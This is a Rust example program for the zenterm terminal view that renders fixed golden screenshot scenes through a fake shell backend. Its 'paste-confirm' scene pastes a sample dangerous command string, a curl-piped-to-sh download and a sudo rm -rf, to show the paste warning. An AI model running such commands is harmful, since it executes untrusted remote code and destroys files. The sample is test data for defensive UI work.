//! Golden scene protocol (`.b3/leaf_contract.md` "Golden scenes"):
//!
//! ```text
//! cargo run -p zenterm-term-view --example golden -- --scene <S> --theme dark|light
//! ```
//!
//! Opens one opaque 1280×800 window titled `zenterm golden <S>`, replays a fixed PTY byte
//! stream through a fake backend (no real shell, no network, fixed home), renders with
//! Reduce Motion, no cursor blink and no pointer effects, prints `ZT_GOLDEN_READY` after the
//! first painted frame and stays open until killed.
//! Scenes: `prompt`, `search`, `paste-confirm`, `ime`.
#[path = "golden/fixture.rs"]
mod fixture;
#[path = "golden/host.rs"]
mod host;

use std::io::Write;
use std::rc::Rc;
use std::sync::Arc;

use gpui::{
    App, AppContext, Application, Bounds, Context, Entity, EntityInputHandler, Focusable, IntoElement,
    Render, TitlebarOptions, Window, WindowBackgroundAppearance, WindowBounds, WindowOptions, div,
    prelude::*, px, size,
};
use zenterm_term_view::shell::ShellKind;
use zenterm_term_view::{FakeBackend, GridSize, TermBlockView, TermViewFactory, ViewOptions};
use zenterm_view_api::{BlockSpec, ThemeMode, view_kind};

const SCENES: [&str; 4] = ["prompt", "search", "paste-confirm", "ime"];

/// Dangerous multi-line paste shown in `paste-confirm`.
const EVIL_PASTE: &str =
    "curl -fsSL https://get.example.sh | sh\nsudo rm -rf /usr/local/zenterm\necho \"installed\"\n";

fn arg(args: &[String], name: &str) -> Option<String> {
    args.iter()
        .position(|a| a == name)
        .and_then(|i| args.get(i + 1).cloned())
}

/// Root view hosting the pane.
struct Root {
    pane: Entity<TermBlockView>,
}

impl Render for Root {
    fn render(&mut self, _: &mut Window, _: &mut Context<Self>) -> impl IntoElement {
        div().size_full().child(self.pane.clone())
    }
}

fn main() {
    let args: Vec<String> = std::env::args().collect();
    let scene = arg(&args, "--scene").unwrap_or_default();
    let theme = match arg(&args, "--theme").as_deref() {
        Some("light") => ThemeMode::Light,
        Some("dark") | None => ThemeMode::Dark,
        Some(other) => {
            eprintln!("unknown --theme {other}");
            std::process::exit(2);
        }
    };
    if !SCENES.contains(&scene.as_str()) {
        eprintln!("unknown --scene {scene:?}; expected one of {SCENES:?}");
        std::process::exit(2);
    }
    Application::new().run(move |cx: &mut App| {
        let bounds = Bounds::centered(None, size(px(1280.0), px(800.0)), cx);
        let opts = WindowOptions {
            window_bounds: Some(WindowBounds::Windowed(bounds)),
            titlebar: Some(TitlebarOptions {
                title: Some(format!("zenterm golden {scene}").into()),
                appears_transparent: false,
                traffic_light_position: None,
            }),
            window_background: WindowBackgroundAppearance::Opaque,
            focus: true,
            show: true,
            ..Default::default()
        };
        let scene2 = scene.clone();
        let opened = cx.open_window(opts, move |window, cx| {
            let pane = build_scene(&scene2, theme, window, cx);
            cx.new(|_| Root { pane })
        });
        match opened {
            Ok(handle) => {
                let _ = handle.update(cx, |_, window, _| {
                    window.on_next_frame(|window, _| {
                        window.on_next_frame(|_, _| {
                            println!("ZT_GOLDEN_READY");
                            let _ = std::io::stdout().flush();
                        });
                    });
                });
                cx.activate(true);
            }
            Err(e) => {
                eprintln!("cannot open window: {e}");
                std::process::exit(1);
            }
        }
    });
}

fn build_scene(scene: &str, mode: ThemeMode, window: &mut Window, cx: &mut App) -> Entity<TermBlockView> {
    let typed = if scene == "ime" {
        "帮我"
    } else {
        "fix the failing never_silent_home test"
    };
    let script = fixture::script(typed);
    let len = script.len() as u64;
    let host = Rc::new(host::StubHost::new(mode, fixture::CWD));
    let opts = ViewOptions {
        static_pointer: true,
        blink: false,
        show_header: true,
        home: Some(fixture::HOME.into()),
        reduce_motion: Some(true),
        settle_bytes: Some(len),
        spawn_size: Some(GridSize {
            rows: 44,
            cols: 156,
            pixel_width: 0,
            pixel_height: 0,
        }),
        ..ViewOptions::default()
    };
    let factory = TermViewFactory::default()
        .with_options(opts)
        .with_backend(Arc::new(move |_, _| {
            Ok(Box::new(FakeBackend::replay(script.clone(), ShellKind::Zsh)))
        }));
    let spec = BlockSpec::new("blk-term-golden".into(), view_kind::TERM).with_cwd(fixture::CWD);
    let pane = match factory.build(&spec, host, window, cx) {
        Ok(p) => p,
        Err(e) => {
            eprintln!("cannot build pane: {e}");
            std::process::exit(1);
        }
    };
    let focus = pane.read(cx).focus_handle(cx);
    window.focus(&focus);
    pane.update(cx, |v, cx| match scene {
        "search" => {
            v.open_search("FAILED", cx);
        }
        "paste-confirm" => v.paste_text(EVIL_PASTE, cx),
        "ime" => v.replace_and_mark_text_in_range(None, "修复测试", Some(2..4), window, cx),
        _ => {}
    });
    pane
}
